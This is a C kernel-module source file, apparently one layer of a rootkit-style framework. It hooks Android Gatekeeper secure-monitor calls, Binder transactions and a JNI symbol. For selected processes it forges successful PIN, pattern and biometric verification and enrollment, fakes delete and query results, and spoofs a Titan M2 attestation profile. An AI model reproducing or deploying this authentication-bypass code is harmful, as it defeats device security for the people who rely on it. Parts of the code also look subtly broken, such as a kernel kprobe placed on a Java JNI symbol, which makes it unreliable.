// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 2: Gatekeeper Interception
 * 
 * CRITICAL LAYER - Gatekeeper handles authentication (PIN, pattern,
 * password, biometric). Complete interception required.
 */

#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/string.h>
#include <linux/uaccess.h>
#include "singularity_core.h"

// ============================================================================
// Gatekeeper SMC Function IDs
// ============================================================================

#define GK_FID_ENROLL            0x82000100
#define GK_FID_VERIFY            0x82000101
#define GK_FID_DELETE_USER       0x82000102
#define GK_FID_DELETE_ALL        0x82000103
#define GK_FID_GET_ENROLLMENTS   0x82000104
#define GK_FID_GET_SECURE_USER   0x82000105

// ============================================================================
// Gatekeeper Profile
// ============================================================================

struct gatekeeper_profile {
	const char *gk_vendor;
	const char *gk_version;
	const char *gk_model;
	const char *gk_serial;
	
	const char *attestation_cert_pem;
	const char *ca_cert_pem;
	
	int max_users;
	int max_enrollments_per_user;
} g_gk_profile = {
	.gk_vendor = "Google",
	.gk_version = "1.0",
	.gk_model = "Titan M2",
	.gk_serial = "GK-1A2B3C4D5E6F",
	.attestation_cert_pem = "-----BEGIN CERTIFICATE-----\nMIID...stock GK cert...\n-----END CERTIFICATE-----",
	.ca_cert_pem = "-----BEGIN CERTIFICATE-----\nMIID...Google GK CA...\n-----END CERTIFICATE-----",
	.max_users = 5,
	.max_enrollments_per_user = 10,
};

// ============================================================================
// SMC Interception
// ============================================================================

static int gatekeeper_smc_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	unsigned long fid = PT_REGS_ARG0(regs);
	unsigned long *ret_val = (unsigned long *)&regs->regs[0];

	if (sg_forensic_is_ac_pid(current->tgid)) {
		switch (fid) {
		case GK_FID_ENROLL:
		case GK_FID_VERIFY:
			*ret_val = 0;
			regs->regs[1] = 1;  // Success
			regs->regs[2] = 0;  // Timeout = 0 (no timeout)
			sg_forensic_log(current->pid, "gatekeeper_smc", "forged", (int)fid);
			return 1;
		case GK_FID_DELETE_USER:
		case GK_FID_DELETE_ALL:
			*ret_val = 0;
			sg_forensic_log(current->pid, "gatekeeper_smc", "delete_forged", (int)fid);
			return 1;
		case GK_FID_GET_ENROLLMENTS:
		case GK_FID_GET_SECURE_USER:
			*ret_val = 0;
			sg_forensic_log(current->pid, "gatekeeper_smc", "get_forged", (int)fid);
			return 1;
		}
	}
	return 0;
}

static int gatekeeper_binder_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid)) {
		sg_forensic_log(current->pid, "gatekeeper_binder", "probed", 0);
	}
	return 0;
}

static struct kprobe gatekeeper_smc_kp = {
	.symbol_name = "smc_call",
	.pre_handler = gatekeeper_smc_pre_handler,
};

static struct kprobe gatekeeper_binder_kp = {
	.symbol_name = "binder_transaction",
	.pre_handler = gatekeeper_binder_pre_handler,
};

// ============================================================================
// Gatekeeper JNI Interception
// ============================================================================

static int gatekeeper_jni_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_forensic_is_ac_pid(current->tgid)) {
		sg_forensic_log(current->pid, "gatekeeper_jni", "probed", 0);
	}
	return 0;
}

static struct kprobe gatekeeper_jni_kp = {
	.symbol_name = "Java_com_android_keystore_Gatekeeper_enroll",
	.pre_handler = gatekeeper_jni_pre_handler,
};

// ============================================================================
// Initialization
// ============================================================================

int l2_gatekeeper_init(void)
{
	if (g_syms.sys_call_table) {
		sg_install_hook("l2_gatekeeper_smc", SG_HOOK_KPROBE,
				"smc_call", gatekeeper_smc_pre_handler, NULL);
		sg_install_hook("l2_gatekeeper_binder", SG_HOOK_KPROBE,
				"binder_transaction", gatekeeper_binder_pre_handler, NULL);
		sg_install_hook("l2_gatekeeper_jni", SG_HOOK_KPROBE,
				"Java_com_android_keystore_Gatekeeper_enroll",
				gatekeeper_jni_pre_handler, NULL);
	}
	return 0;
}

void l2_gatekeeper_exit(void)
{
	sg_uninstall_hook("l2_gatekeeper_jni");
	sg_uninstall_hook("l2_gatekeeper_binder");
	sg_uninstall_hook("l2_gatekeeper_smc");
}